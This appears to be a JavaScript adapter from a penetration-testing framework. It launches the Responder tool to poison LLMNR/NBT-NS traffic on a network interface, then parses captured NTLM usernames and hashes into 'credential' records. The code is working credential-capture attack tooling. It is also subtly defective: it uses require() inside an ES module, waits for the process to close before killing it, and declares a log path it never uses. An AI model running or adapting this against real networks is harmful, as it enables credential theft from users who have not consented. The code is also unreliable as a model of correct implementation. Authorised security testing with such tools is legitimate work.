import { spawn } from 'child_process';
import { killProcess } from '../utils/child-spawn.js';
import logger from '../utils/logger.js';
import BaseAdapter from './base-adapter.js';

/**
 * ResponderAdapter — LLMNR/NBT-NS security assessment via Responder.
 * Identifies credential exposure risks by testing LLMNR/NBT-NS responses.
 */
class ResponderAdapter extends BaseAdapter {
  constructor(options = {}) {
    super('responder');
    this.responderPath = options.responderPath || this._findResponder();
    this.timeoutMs = options.timeoutMs || 60_000;
    this._db = options.db || null;
    this._scanId = options.scanId || null;
    this._proc = null;
  }

  async _doExecute({ target, port, service, options = {} }) {
    const iface = options.interface || 'eth0';
    const listenDuration = options.duration || 30_000;
    const logDir = `/usr/share/responder/logs`;

    logger.infoColored('Responder', `Poisoning on ${iface} for ${listenDuration} ms`);

    try {
      this._proc = spawn(this.responderPath, ['-I', iface, '-wrf'], {
        stdio: 'pipe', shell: false,
        env: { ...process.env, PYTHONUNBUFFERED: '1' }
      });

      // Prevent unhandled error events from crashing the process
      this._proc.on('error', (err) => {
        logger.warning(`[Responder] Failed to start: ${err.message}`);
      });

      await new Promise(r => setTimeout(r, listenDuration));
      const { stdout, stderr } = await this._readLogs(this._proc);
      this._proc.kill('SIGTERM');

      const hashes = this._parseHashes(stdout + stderr);
      return this._makeResult({
        target, port, service: 'llmnr',
        success: hashes.length > 0,
        vulnerabilities: hashes,
        rawOutput: stdout + stderr
      });

    } catch (err) {
      if (this._proc) { try { this._proc.kill(); } catch {} }
      return this._makeResult({ target, port, service: 'llmnr', error: err.message });
    }
  }

  async _readLogs(proc) {
    return new Promise((resolve) => {
      let stdout = '', stderr = '';
      proc.stdout.on('data', d => { stdout += d.toString(); });
      proc.stderr.on('data', d => { stderr += d.toString(); });
      proc.on('close', () => resolve({ stdout, stderr }));
    });
  }

  _parseHashes(output) {
    const hashes = [];
    const hashRegex = /NTLM\s+(?:v2)?:\s*(.+?):(.+?):/gi;
    let m;
    while ((m = hashRegex.exec(output)) !== null) {
      hashes.push({
        id: `responder-${Date.now()}-${hashes.length}`,
        name: `NTLM Hash captured: ${m[1]}`,
        severity: 'high',
        credential: `${m[1]}:${m[2]}`
      });
    }
    return hashes;
  }

  _findResponder() {
    // Linux is case-sensitive - use lowercase 'responder'
    for (const c of ['responder', '/usr/bin/responder', '/usr/share/responder/Responder.py']) {
      if (binaryExists(c)) return c;
    }
    return 'responder'; // Fallback to lowercase
  }
}

function binaryExists(p) {
  try {
    const { execSync } = require('child_process');
    execSync(`which "${p}" 2>/dev/null`, { stdio: 'ignore' });
    return true;
  } catch { return false; }
}
ResponderAdapter.validateOutput = (result) => {
  const missing = ['target', 'adapter'].filter(f => result[f] == null);
  if (missing.length) throw new TypeError(`ResponderAdapter missing fields: ${missing.join(', ')}`);
};
export default ResponderAdapter;
